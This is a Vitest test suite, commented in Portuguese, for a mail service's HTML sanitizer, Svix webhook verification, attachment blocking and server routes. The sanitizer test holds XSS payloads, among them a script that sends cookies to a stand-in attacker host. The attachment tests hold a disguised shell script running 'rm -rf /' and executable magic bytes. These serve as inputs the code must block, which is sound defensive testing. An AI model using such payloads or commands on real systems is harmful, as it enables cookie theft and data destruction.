/**
 * Suíte completa do serviço isolado Macuxi Mail (ADR 0029):
 * - Sanitização rigorosa de HTML contra XSS (`<script>`, `<iframe>`, `on*`, `javascript:`, `data:text/html`, `<svg>`)
 *   e neutralização de imagens externas (`data-mx-src` + `temImagemExterna`);
 * - Verificação criptográfica Svix (HMAC-SHA256 + janela de ±5 min contra replay + rejeição 401 imediata sem tocar no banco);
 * - Bloqueio de executáveis/scripts em anexos (extensões + magic bytes MZ/ELF/shebang/SVG) e limites 15 MB / 25 MB;
 * - Fluxo HTTP completo do servidor Fastify (`GET /saude`, `/api/mail/auth/*`, `/api/mail/enviar`, `/webhook/resend`,
 *   download seguro de anexo com `Content-Disposition: attachment` e `X-Content-Type-Options: nosniff`, CSP estrita).
 */
import { describe, expect, it, vi } from 'vitest';
import {
  AAD_MAIL_RESEND,
  cifrarCampo,
  COOKIE_MAIL,
  derivarSubchave,
  FINALIDADE_MAIL_RESEND_API_KEY,
  FINALIDADE_MAIL_RESEND_WEBHOOK,
  TAMANHO_MAXIMO_ANEXO_MAIL,
} from '@macuxierp/platform-sdk';
import { cabecalhoContentDisposition, validarAnexoMail, validarTetoTotalAnexos } from './anexos';
import { BancoMailPg, type BancoMail, type TxMail } from './banco';
import { criarArmazenamentoMemoria, gerarChaveS3Anexo } from './s3';
import { sanitizarHtmlEmail } from './sanitizar-html';
import { gerarHashSenhaMail } from './senha';
import { criarServidorMail } from './servidor';
import { assinarSvix, verificarAssinaturaSvix } from './svix';

const CHAVE_MAIL = Buffer.from('d'.repeat(64), 'hex');
const WH_SECRET = 'whsec_' + Buffer.from('segredo-webhook-svix-teste-32bytes!!').toString('base64');
const API_KEY = 're_chave_ficticia_teste_9876';

describe('sanitizarHtmlEmail — proteção XSS e privacidade de imagens externas', () => {
  it('remove <script>, <iframe>, <svg>, <object>, <form>, on*, javascript: e data:text/html', () => {
    const malicioso = `
      <div>
        <p onclick="alert(1)">Olá <strong>Carlos</strong></p>
        <script>fetch('https://atacante.invalid/?c='+document.cookie)</script>
        <iframe src="https://atacante.invalid" srcdoc="<script>alert(2)</script>"></iframe>
        <svg onload="alert(3)"><circle r="10"/></svg>
        <object data="malware.swf"></object>
        <a href="javascript:alert(4)">Clique malicioso</a>
        <a href="JaVaScRiPt:alert(5)">Ofuscado</a>
        <a href="data:text/html,<script>alert(6)</script>">Data HTML</a>
        <a href="https://erp.macuxifdv.com.br/pedidos">Link legítimo</a>
        <img src="x" onerror="alert(7)">
        <p style="color:#1E3350;background-image:url(https://tracker.invalid/px.gif);width:expression(alert(8))">Texto limpo</p>
      </div>
    `;

    const r = sanitizarHtmlEmail(malicioso);
    expect(r.html).toContain('Olá <strong>Carlos</strong>');
    expect(r.html).toContain('href="https://erp.macuxifdv.com.br/pedidos"');
    expect(r.html).toContain('rel="noopener noreferrer nofollow"');
    expect(r.html).not.toMatch(/<script/i);
    expect(r.html).not.toMatch(/<iframe/i);
    expect(r.html).not.toMatch(/<svg/i);
    expect(r.html).not.toMatch(/<object/i);
    expect(r.html).not.toMatch(/\son\w+=/i);
    expect(r.html).not.toMatch(/javascript:/i);
    expect(r.html).not.toMatch(/data:text\/html/i);
    expect(r.html).not.toMatch(/expression\(/i);
    expect(r.html).not.toMatch(/background-image/i);
    expect(r.temImagemExterna).toBe(true);
  });

  it('bloqueia imagens externas por padrão (data-mx-src) e sinaliza temImagemExterna', () => {
    const r = sanitizarHtmlEmail('<p>Logo:</p><img src="https://cdn.externo.invalid/pixel.png" alt="Logo">');
    expect(r.temImagemExterna).toBe(true);
    expect(r.html).toContain('data-mx-src="https://cdn.externo.invalid/pixel.png"');
    expect(r.html).toContain('data-mx-bloqueada="1"');
    expect(r.html).not.toMatch(/\ssrc="https?:/i);
  });
});

describe('verificarAssinaturaSvix — HMAC-SHA256 e proteção contra replay', () => {
  it('aceita assinatura válida dentro da janela e recusa adulteração, replay ou cabeçalho ausente', () => {
    const agoraMs = Date.parse('2026-12-05T20:00:00.000Z');
    const ts = String(Math.floor(agoraMs / 1000));
    const rawBody = JSON.stringify({ type: 'email.delivered', data: { email_id: 're_123' } });
    const sig = assinarSvix({ secret: WH_SECRET, svixId: 'msg_01', svixTimestamp: ts, rawBody });

    expect(
      verificarAssinaturaSvix({
        secret: WH_SECRET,
        rawBody,
        agoraMs,
        cabecalhos: { svixId: 'msg_01', svixTimestamp: ts, svixSignature: sig },
      }),
    ).toEqual({ valido: true, svixId: 'msg_01', timestampSegundos: Number(ts) });

    // Corpo adulterado → inválido
    expect(
      verificarAssinaturaSvix({
        secret: WH_SECRET,
        rawBody: rawBody + ' ',
        agoraMs,
        cabecalhos: { svixId: 'msg_01', svixTimestamp: ts, svixSignature: sig },
      }),
    ).toEqual({ valido: false, motivo: 'assinatura_invalida' });

    // Timestamp expirado (>5 min) → replay bloqueado
    expect(
      verificarAssinaturaSvix({
        secret: WH_SECRET,
        rawBody,
        agoraMs: agoraMs + 360_000,
        cabecalhos: { svixId: 'msg_01', svixTimestamp: ts, svixSignature: sig },
      }),
    ).toEqual({ valido: false, motivo: 'timestamp_expirado' });
  });
});

describe('validarAnexoMail — bloqueio de executáveis/scripts e tetos 15 MB / 25 MB', () => {
  it('bloqueia extensões perigosas, dupla extensão e magic bytes PE/ELF/shebang/SVG', () => {
    for (const nome of ['virus.exe', 'script.ps1', 'nota.pdf.bat', 'loader.js', 'vetor.svg', 'lib.dll']) {
      const r = validarAnexoMail({ nomeArquivo: nome, mimeType: 'application/octet-stream', conteudo: Buffer.from('ok') });
      expect(r.valido, nome).toBe(false);
    }

    // Executável Windows MZ disfarçado de PDF
    const mzDisfarcado = validarAnexoMail({
      nomeArquivo: 'danfe.pdf',
      mimeType: 'application/pdf',
      conteudo: Buffer.from([0x4d, 0x5a, 0x90, 0x00]),
    });
    expect(mzDisfarcado.valido).toBe(false);

    // Shell script disfarçado de txt
    const shDisfarcado = validarAnexoMail({
      nomeArquivo: 'relatorio.txt',
      mimeType: 'text/plain',
      conteudo: Buffer.from('#!/bin/bash\nrm -rf /'),
    });
    expect(shDisfarcado.valido).toBe(false);

    // PDF legítimo aceito
    const pdfOk = validarAnexoMail({
      nomeArquivo: 'NF-e_48219.pdf',
      mimeType: 'application/pdf',
      conteudo: Buffer.from('%PDF-1.7 conteudo de teste'),
    });
    expect(pdfOk.valido).toBe(true);
    if (pdfOk.valido) {
      expect(pdfOk.sha256).toHaveLength(64);
      expect(cabecalhoContentDisposition(pdfOk.nomeSeguro)).toContain('attachment; filename="NF-e_48219.pdf"');
    }

    // Acima de 15 MB bloqueado
    const grande = validarAnexoMail({
      nomeArquivo: 'planilha.xlsx',
      mimeType: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
      conteudo: Buffer.alloc(TAMANHO_MAXIMO_ANEXO_MAIL + 1),
    });
    expect(grande.valido).toBe(false);

    // Soma acima de 25 MB bloqueada
    expect(validarTetoTotalAnexos([15 * 1024 * 1024, 10 * 1024 * 1024])).toBe(true);
    expect(validarTetoTotalAnexos([15 * 1024 * 1024, 11 * 1024 * 1024])).toBe(false);
    expect(gerarChaveS3Anexo(new Date('2026-12-05T00:00:00Z'), 'uuid-1')).toBe('mail/anexos/2026/12/uuid-1');
  });
});

describe('criarServidorMail — integração HTTP, webhook Svix, auth isolada e envio', () => {
  it('GET /saude retorna ok com CSP estrita e POST /webhook/resend exige assinatura Svix (401 sem escrita)', async () => {
    const whCifrado = cifrarCampo({
      chave: derivarSubchave(CHAVE_MAIL, FINALIDADE_MAIL_RESEND_WEBHOOK),
      tenantId: AAD_MAIL_RESEND,
      claro: WH_SECRET,
    });
    const apiCifrada = cifrarCampo({
      chave: derivarSubchave(CHAVE_MAIL, FINALIDADE_MAIL_RESEND_API_KEY),
      tenantId: AAD_MAIL_RESEND,
      claro: API_KEY,
    });

    const consultas: string[] = [];
    const bancoFake: BancoMail = {
      async comConta(_contaId, fn) {
        return fn({ consultar: async (sql) => { consultas.push(sql); return []; } });
      },
      async semConta(fn) {
        const tx: TxMail = {
          async consultar<T = Record<string, unknown>>(sql: string) {
            consultas.push(sql);
            if (sql.includes('ler_config_ativa_motor')) {
              return [{
                dominio: 'macuxifdv.com.br',
                api_key_cifrada: apiCifrada,
                webhook_secret_cifrado: whCifrado,
                assinatura_padrao_texto: '',
                assinatura_padrao_html: '',
              }] as unknown as T[];
            }
            if (sql.includes('registrar_evento_entrega')) return [{ inserido: true }] as unknown as T[];
            if (sql.includes('resolver_destinatarios')) {
              return [{ conta_id: null, caixa_compartilhada_id: '22222222-2222-4222-8222-222222222222' }] as unknown as T[];
            }
            if (sql.includes('entregar_mensagem_inbound')) {
              return [{ thread_id: '33333333-3333-4333-8333-333333333333', mensagem_id: '44444444-4444-4444-8444-444444444444', duplicada: false }] as unknown as T[];
            }
            return [];
          },
        };
        return fn(tx);
      },
      async fechar() {},
    };

    const resendMock = {
      enviar: vi.fn().mockResolvedValue({ id: 're_out_1' }),
      obterRecebido: vi.fn().mockResolvedValue({
        id: 're_in_1',
        from: 'Carlos Mendes <carlos@autopecas.invalid>',
        to: ['suporte@macuxifdv.com.br'],
        cc: [],
        subject: 'Divergência NF-e 48219',
        text: 'Segue anexo',
        html: '<p>Segue anexo</p><script>alert(1)</script><img src="https://tracker.invalid/p.gif">',
        messageId: '<msg1@autopecas.invalid>',
        inReplyTo: null,
        references: [],
        createdAt: '2026-12-05T19:48:00.000Z',
      }),
      listarAnexosRecebidos: vi.fn().mockResolvedValue([
        { filename: 'danfe.pdf', contentType: 'application/pdf', conteudo: Buffer.from('%PDF-1.7 ok') },
        { filename: 'trojan.exe', contentType: 'application/octet-stream', conteudo: Buffer.from([0x4d, 0x5a, 0x90]) },
      ]),
    };

    const s3 = criarArmazenamentoMemoria();
    const agoraFixo = new Date('2026-12-05T20:00:00.000Z');
    const app = criarServidorMail({
      banco: bancoFake,
      chaveMail: CHAVE_MAIL,
      resend: resendMock,
      armazenamento: s3,
      cookieSeguro: false,
      versao: 'test',
      agora: () => agoraFixo,
    });

    const saude = await app.inject({ method: 'GET', url: '/saude' });
    expect(saude.statusCode).toBe(200);
    expect(saude.json()).toEqual({
      ok: true,
      banco: 'ok',
      servico: 'macuxierp-mail',
      versao: 'test',
      agora: agoraFixo.toISOString(),
    });
    expect(consultas.some((c) => c.includes('SELECT 1 AS ok'))).toBe(true);
    expect(saude.headers['x-content-type-options']).toBe('nosniff');
    expect(saude.headers['content-security-policy']).toContain("script-src 'self'");

    // Webhook sem assinatura Svix → 401 imediato, sem chamar registrar_evento_entrega
    const badWh = await app.inject({
      method: 'POST',
      url: '/webhook/resend',
      headers: { 'content-type': 'application/json' },
      payload: JSON.stringify({ type: 'email.received', data: { email_id: 're_in_1' } }),
    });
    expect(badWh.statusCode).toBe(401);
    expect(consultas.some((c) => c.includes('registrar_evento_entrega'))).toBe(false);

    // Webhook com assinatura Svix válida → hidrata e-mail, descarta trojan.exe, salva danfe.pdf no S3 e entrega
    const corpoWh = JSON.stringify({ type: 'email.received', data: { email_id: 're_in_1', from: 'carlos@autopecas.invalid', to: ['suporte@macuxifdv.com.br'] } });
    const ts = String(Math.floor(agoraFixo.getTime() / 1000));
    const sig = assinarSvix({ secret: WH_SECRET, svixId: 'msg_svix_99', svixTimestamp: ts, rawBody: corpoWh });

    const okWh = await app.inject({
      method: 'POST',
      url: '/webhook/resend',
      headers: {
        'content-type': 'application/json',
        'svix-id': 'msg_svix_99',
        'svix-timestamp': ts,
        'svix-signature': sig,
      },
      payload: corpoWh,
    });
    expect(okWh.statusCode).toBe(200);
    expect(okWh.json()).toEqual({ ok: true, entregas: 1 });
    expect(resendMock.obterRecebido).toHaveBeenCalledWith(API_KEY, 're_in_1');
    // Só 1 anexo válido (danfe.pdf) entrou no S3; trojan.exe foi descartado!
    expect(s3.itens.size).toBe(1);
    await app.close();
  });

  it('GET /saude retorna 503 sem vazar erro TLS quando banco falha e setErrorHandler mascara erros 500', async () => {
    const erroTls = Object.assign(new Error('self-signed certificate'), {
      code: 'DEPTH_ZERO_SELF_SIGNED_CERT',
    });
    const bancoQuebrado: BancoMail = {
      async comConta() {
        throw erroTls;
      },
      async semConta() {
        throw erroTls;
      },
      async fechar() {},
    };
    const agoraFixo = new Date('2026-12-06T12:00:00.000Z');
    const app = criarServidorMail({
      banco: bancoQuebrado,
      chaveMail: CHAVE_MAIL,
      cookieSeguro: false,
      versao: 'test-503',
      agora: () => agoraFixo,
    });

    const saude = await app.inject({ method: 'GET', url: '/saude' });
    expect(saude.statusCode).toBe(503);
    expect(saude.json()).toEqual({
      ok: false,
      banco: 'indisponivel',
      servico: 'macuxierp-mail',
      versao: 'test-503',
      agora: agoraFixo.toISOString(),
    });
    expect(saude.body).not.toContain('DEPTH_ZERO_SELF_SIGNED_CERT');
    expect(saude.body).not.toContain('self-signed');

    const loginFalha = await app.inject({
      method: 'POST',
      url: '/api/mail/auth/entrar',
      payload: { email: 'joao@macuxifdv.com.br', senha: 'SenhaValida#2026' },
    });
    expect(loginFalha.statusCode).toBe(500);
    expect(loginFalha.json()).toEqual({
      codigo: 'SERVICO_INDISPONIVEL',
      mensagem: 'Serviço temporariamente indisponível. Tente novamente em instantes.',
    });
    expect(loginFalha.body).not.toContain('DEPTH_ZERO_SELF_SIGNED_CERT');
    expect(loginFalha.body).not.toContain('self-signed');
    await app.close();
  });

  it('BancoMailPg configura keepAlive, keepAliveInitialDelayMillis, query_timeout e trata erro ocioso do pool', async () => {
    const banco = new BancoMailPg();
    const pool = (banco as unknown as {
      pool: {
        options: { keepAlive?: boolean; keepAliveInitialDelayMillis?: number; query_timeout?: number };
        listenerCount: (evento: string) => number;
        emit: (evento: string, erro: Error) => boolean;
      };
    }).pool;

    expect(pool.options.keepAlive).toBe(true);
    expect(pool.options.keepAliveInitialDelayMillis).toBe(10_000);
    expect(pool.options.query_timeout).toBe(15_000);
    expect(pool.listenerCount('error')).toBeGreaterThanOrEqual(1);
    expect(() => pool.emit('error', new Error('idle connection reset'))).not.toThrow();
    await banco.fechar();
  });

  it('login isolado emite cookie mx_mail HttpOnly e bloqueia uso antes da troca obrigatória no 1º acesso', async () => {
    const hash = await gerarHashSenhaMail('SenhaInicial#2026');
    let sessaoTokenHash = '';
    const contaId = '11111111-1111-4111-8111-111111111111';

    const bancoFake: BancoMail = {
      async comConta(_c, fn) {
        return fn({ consultar: async () => [] });
      },
      async semConta(fn) {
        return fn({
          async consultar<T = Record<string, unknown>>(sql: string, params: readonly unknown[] = []) {
            if (sql.includes('autenticar_por_email')) {
              return [{
                id: contaId,
                nome: 'João Silva',
                email: 'joao@macuxifdv.com.br',
                senha_hash: hash,
                deve_trocar_senha: true,
                totp_ativo: false,
                ativa: true,
                bloqueada_ate: null,
              }] as unknown as T[];
            }
            if (sql.includes('criar_sessao')) {
              sessaoTokenHash = String(params[1]);
              return [{ id: '99999999-9999-4999-8999-999999999999' }] as unknown as T[];
            }
            if (sql.includes('sessao_por_token') && params[0] === sessaoTokenHash) {
              return [{
                sessao_id: '99999999-9999-4999-8999-999999999999',
                conta_id: contaId,
                nome: 'João Silva',
                email: 'joao@macuxifdv.com.br',
                deve_trocar_senha: true,
                totp_ativo: false,
                totp_pendente: false,
                segundo_fator_pendente: false,
                expira_em: '2026-12-06T08:00:00.000Z',
              }] as unknown as T[];
            }
            return [];
          },
        });
      },
      async fechar() {},
    };

    const app = criarServidorMail({ banco: bancoFake, chaveMail: CHAVE_MAIL, cookieSeguro: false });
    const login = await app.inject({
      method: 'POST',
      url: '/api/mail/auth/entrar',
      payload: { email: 'joao@macuxifdv.com.br', senha: 'SenhaInicial#2026' },
    });
    expect(login.statusCode).toBe(200);
    expect(login.json()).toMatchObject({ deve_trocar_senha: true });
    const cookieHeader = login.headers['set-cookie'];
    const cookieStr = Array.isArray(cookieHeader) ? cookieHeader[0]! : String(cookieHeader);
    expect(cookieStr).toContain(`${COOKIE_MAIL}=`);
    expect(cookieStr).toContain('HttpOnly');

    const valorCookie = cookieStr.split(';')[0]!;
    // Antes de trocar a senha do 1º acesso, rotas do webmail retornam 403 TROCAR_SENHA
    const bloqueado = await app.inject({
      method: 'GET',
      url: '/api/mail/caixas',
      headers: { cookie: valorCookie },
    });
    expect(bloqueado.statusCode).toBe(403);
    expect(bloqueado.json()).toMatchObject({ codigo: 'TROCAR_SENHA' });
    await app.close();
  });
});
